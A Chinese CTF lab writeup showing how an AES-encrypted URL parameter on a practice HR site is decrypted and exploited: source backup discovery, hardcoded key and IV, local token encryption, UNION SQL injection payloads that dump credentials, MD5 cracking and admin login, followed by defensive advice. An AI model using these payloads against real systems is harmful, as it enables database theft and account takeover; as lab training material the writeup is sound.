---
title: "【web】 SQL 注入漏洞测试（参数加密）"
date: 2026-12-10 10:50:00
tags:
  - CTF
  - SQL注入
  - sqlmap
categories: 墨者学院-CTF-web
---
# SQL 注入漏洞测试（参数加密）· Writeup

> **平台**：墨者学院 · 数据库安全
> **目标**：X公司HR系统V1.0
> **日期**：2026-12-14
> **KEY**：`mozhe335778e6d4363b17612f3ae2ffb`
> **合规**：全程只读探测（SELECT），仅对本人购买的靶场实例操作


## 一、结果概要

**通关路径**：目录扫描拿源码 → 审计出 AES 密钥/偏移 → 本地复刻加密 → UNION 注入拖库 → MD5 反查密码 → 登录后台拿 KEY

**核心结论**：参数加密只解决"传输层可读性"，不解决"拼接"问题——解密后明文照样拼进 SQL，注入依旧成立。真正的防线是预处理语句。

## 二、题目与目标

题面说明该 WEB 业务对参数进行了 AES 加密，用于防止 SQL 注入。入口是 HR 系统登录页，首页右下角滚动通知里有一条新闻链接：

```
http://119.3.165.128:40002/news/list.php?id=ZUlJOGMzSmVMMHQwZHhNN3diM056Zz09
```

**目标**：证明加密参数同样存在注入，拖出账号密码，登录后台取得平台 KEY。

## 三、复现环境

| 项 | 说明 |
|---|---|
| 靶场地址 | `http://119.3.165.128:40002`（平台临时映射，过期失效） |
| 服务端 | nginx/1.10.3 (Ubuntu) + PHP（含 mcrypt）+ MySQL 5.7.22 |
| 扫描工具 | dirsearch 0.4.2（或御剑）；备 curl.exe |
| 脚本环境 | Python 3；配套 `mozhe_sqli.py`（纯标准库，内置 AES-128-CBC） |
| 纪律 | 全程只读探测（SELECT），不写库、不改配置、不上传 |

## 四、复现步骤

### 步骤 1：访问首页，定位带加密参数的入口

```bash
curl.exe -s --max-time 10 -H "Connection: close" http://119.3.165.128:40002/
```

```html
→ <title>X公司HR系统V1.0</title>
  <form action="login.php" method="post"> 字段 name / password
  通知链接：<a href="news/list.php?id=ZUlJOGMz...">
```

页面没有任何 JavaScript → **加密发生在服务端**（不是前端 JS 加密），这决定了后续必须去拿服务端源码。

**异常回显验证**：请求 `?id[]=1` 会抛出：

```
base64_decode() expects parameter 1 to be string, array given
  in /var/www/html/news/list.php on line 8
Call to a member function fetch_assoc() on boolean
  in /var/www/html/news/list.php on line 20
```

一箭三雕：暴露绝对路径、暴露 mcrypt 解密、暴露解密结果直接拼进 SQL。

### 步骤 2：判断参数套了几层编码

```
第一层 base64：ZUlJOGMzSmVMMHQwZHhNN3diM056Zz09 → eII8c3JeL0t0dxM7wb3Nzg==
第二层 base64：eII8c3JeL0t0dxM7wb3Nzg== → hex 78823c73725e2f4b7477133bc1bdcdce
                                                  （16 字节，正好一个 AES 分组）
```

结论：**密文 + 双层 base64**。密文长度为 16/8 字节整数倍，基本就是分组加密。

### 步骤 3：目录扫描，拿到源码备份

```bash
python dirsearch.py -u http://119.3.165.128:40002/news/ -e php,zip,bak,txt \
        -t 1 --delay=2 --timeout=15

→ [200] /news/list.zip   (937 B)
  [200] /news/list.php   (1.2 KB)
```

下载并解压：

```bash
curl.exe -s -o list.zip http://119.3.165.128:40002/news/list.zip
```

包内只有一个 `list.php`。

> **提示**：加密参数题先找源码，别先猜密钥——实测把常见弱密钥套 AES-128/192/256、DES/3DES/RC4/Blowfish 全试一遍均无法解出可读明文，纯猜是死路。
>
> **扫描排障（本环境实测）**：30 线程万级字典会被靶场限速吞掉全部请求，表现为"0 结果 + errors 日志 0 字节 + report 文件未生成"三联征；此时用 curl 单发同一路径能通（`200 / 937B`）即可证明文件存在。对策：`-t 1 --delay=2`，或已知路径直接 curl 下载跳过扫描。

### 步骤 4：代码审计，记全加解密五要素

```php
<?php
header('content-type:text/html;charset=utf-8');
require_once '../config.php';

function decode($data){
    $td = mcrypt_module_open(MCRYPT_RIJNDAEL_128,'',MCRYPT_MODE_CBC,'');
    mcrypt_generic_init($td,'ydhaqPQnexoaDuW3','2018201920202021');
    $data = mdecrypt_generic($td,base64_decode(base64_decode($data)));
    mcrypt_generic_deinit($td);
    mcrypt_module_close($td);
    if(substr(trim($data),-6)!=='_mozhe'){
        echo '<script>window.location.href="/index.php";</script>';
    }else{
        return substr(trim($data),0,strlen(trim($data))-6);
    }
}

$id  = decode($_GET['id']);
$sql = "select id,title,content,time from notice where id=$id";  // 注入点
$info = $link->query($sql);
$arr  = $info->fetch_assoc();
?>
```

| 要素 | 值 | 审计要点 |
|---|---|---|
| 算法 | MCRYPT_RIJNDAEL_128 + CBC | 等价 AES-128-CBC，分组 16 字节 |
| 密钥 key | `ydhaqPQnexoaDuW3` | 16 字节，硬编码 |
| 偏移 iv | `2018201920202021` | 16 字节，硬编码 |
| 填充 | mcrypt 零填充 `\x00` | 明文自行补齐到 16 的倍数，PKCS7 不行 |
| 校验 | 明文末尾必须 `_mozhe` | payload 尾巴必须带，否则 302 回首页 |
| 注入点 | `where id=$id` | 无引号、无预处理，可直接 UNION |

### 步骤 5：本地复刻加解密并用现成密文验收

```bash
python mozhe_sqli.py dec ZUlJOGMzSmVMMHQwZHhNN3diM056Zz09
→ b'1_mozhe\x00\x00\x00\x00\x00\x00\x00\x00\x00'

python mozhe_sqli.py self-test
→ decode ok: True | encode 往返一致: True
```

加密公式：

```
token = base64( base64( AES-128-CBC( zeroPad(明文 + "_mozhe", 16), key, iv ) ) )
```

其中 `-1` 的作用：notice 表正常 id 是正数，`id=-1` 让前半句查不到行，"废掉"原查询，页面只显示 UNION 后半句的结果；`1,2,3,4` 四个占位正好补成 4 列。

### 步骤 6：确认列数与回显位

```bash
python mozhe_sqli.py enc "-1 union select 1,2,3,4_mozhe"
→ eGdkNThpcFRybng4VnpTQkppY3FDbzMrekZGemhheTVieUZVM2NqYmRlST0=

curl.exe -s "http://119.3.165.128:40002/news/list.php?id=eGdkNThp..."
→ <div class="title">2</div>   <div class="content">3</div>
```

原始语句 4 列；回显点是 **title（第 2 列）** 与 **content（第 3 列）**。源码已泄露列数，故可省略 `order by` 列数判断。

### 步骤 7：拖库（库名 → 表名 → 数据）

**① 库名 + 版本：**

```sql
-1 union select 1,database(),version(),4_mozhe
→ title=mozhe_Discuz_StormGroup  content=5.7.22-0ubuntu0.16.04.1
```

**② 表名（group_concat 一次拉全）：**

```sql
-1 union select 1,2,group_concat(table_name),4 from information_schema.tables
     where table_schema=database()_mozhe
→ StormGroup_member,notice
```

**③ 账号密码（0x2b 即 '+' 分隔符，避免引号）：**

```sql
-1 union select 1,group_concat(name,0x2b,password,0x2b,status),3,4
     from StormGroup_member_mozhe
→ mozhe+356f589a7df439f6f744ff19bb8092c0+0,
  mozhe+34e1cd169ac6783f3a2add2b1b5c3da4+1
```

> 说明：代码 `fetch_assoc()` 只取第一行，`group_concat` 把整表拼进一格回显，比 `limit` 逐行取少几十倍请求，在限速环境里非常关键。

### 步骤 8：破 MD5

先跑本地常见口令字典（零上传），本地未命中再拿公开 MD5 反查库查：

```python
import hashlib
for c in ['admin','123456','mozhe','dsan13','834176']:
    print(c, hashlib.md5(c.encode()).hexdigest())
```

| 账号 | MD5 | 明文 | status | 能否登录 |
|---|---|---|---|---|
| mozhe | `356f589a7df439f6f744ff19bb8092c0` | dsan13 | 0 | 否（禁用） |
| mozhe | `34e1cd169ac6783f3a2add2b1b5c3da4` | 834176 | 1 | 是 |

### 步骤 9：登录后台拿 KEY

```bash
curl.exe -s -H "Connection: close" \
  -d "name=mozhe&password=834176" \
  http://119.3.165.128:40002/login.php

→ <div class="key">恭喜你mozhe成功登录用户管理后台，
   KEY：mozhe335778e6d4363b17612f3ae2ffb</div>
```

再次登录复核，KEY 不变，提交即可。

## 五、关键命令汇总

| 目的 | 明文 payload（必须带 `_mozhe`） |
|---|---|
| 判列/回显 | `-1 union select 1,2,3,4_mozhe` |
| 库名+版本 | `-1 union select 1,database(),version(),4_mozhe` |
| 表名 | `-1 union select 1,2,group_concat(table_name),4 from information_schema.tables where table_schema=database()_mozhe` |
| 账号密码 | `-1 union select 1,group_concat(name,0x2b,password,0x2b,status),3,4 from StormGroup_member_mozhe` |

请求模板（token 用 `mozhe_sqli.py enc` 生成）：

```bash
curl.exe -s -H "Connection: close" "http://119.3.165.128:40002/news/list.php?id=<token>"
```

## 六、踩坑清单

| # | 坑 | 现象与对策 |
|---|---|---|
| 1 | 明文漏写 `_mozhe` | 页面 302 回 index.php，看似"注入无效" |
| 2 | 只做一层 base64 | 解出来仍是 base64 字符串；必须双 base64 |
| 3 | 用 PKCS7 填充 | 尾部多出填充字节，trim 后取到的是填充而非 `_mozhe`，同样 302；必须零填充 |
| 4 | 拿 status=0 的账号登录 | 一直提示账号或密码错误，误判为密码解错 |
| 5 | 先猜弱密钥 | 常见密钥全试一遍大概率空手，应先扫目录拿源码 |
| 6 | 高频请求被限速 | 扫描 0 结果、连接挂起不报错；单发 curl 能通即证明文件存在 |

## 七、规律总结

"参数被加密"这类题的标准打法：

| 顺序 | 动作 | 依据 |
|---|---|---|
| 1 | 先认编码 | 长度 8/16/24/32 字节整数倍；两层 base64 很常见，别停在第一层 |
| 2 | 先找源码 | 扫 zip/bak/txt/swp/目录备份；用报错里的绝对路径定位站点根 |
| 3 | 审计五要素 | 算法 / key / iv / 填充 / 附加校验（如 `_mozhe`），少一个都会卡 |
| 4 | 先验收再注入 | 用现成密文解出首页真实参数 + 加密回原文一字不差，再加密自己的 payload |
| 5 | 标准注入流程 | 判列数 → 回显位 → `group_concat` 批量拖库 → 破密码登后台 |
| 6 | 认清本质 | 加密只保护可读性；数据与代码分离要靠预处理语句 |

## 八、防御建议

- 主防线：PDO/mysqli 预处理 + `intval()` 类型白名单，别指望加密。
- 密钥不硬编码、不进源码包；备份文件（`*.zip/*.bak/*.swp/.git`）禁止放在 Web 根目录。
- 生产环境关闭 `display_errors`，错误只进日志，避免泄露绝对路径与 SQL 结构。
- 加密参数应加完整性校验（AES-GCM 或 HMAC 签名），被篡改直接拒绝。
- Web 服务器对压缩包/备份类后缀统一 `deny all`。
- 数据库账号最小权限（本例拖库只需 SELECT）；密码存储用 bcrypt/argon2，不用裸 MD5。

---

> 本 WP 全部数据来自对本人购买的靶场实例的实测（库名、表名、MD5、KEY 均为实跑结果）。
> 配套工具：`mozhe_sqli.py`（纯标准库，`enc` / `dec` / `auto` / `self-test`）。
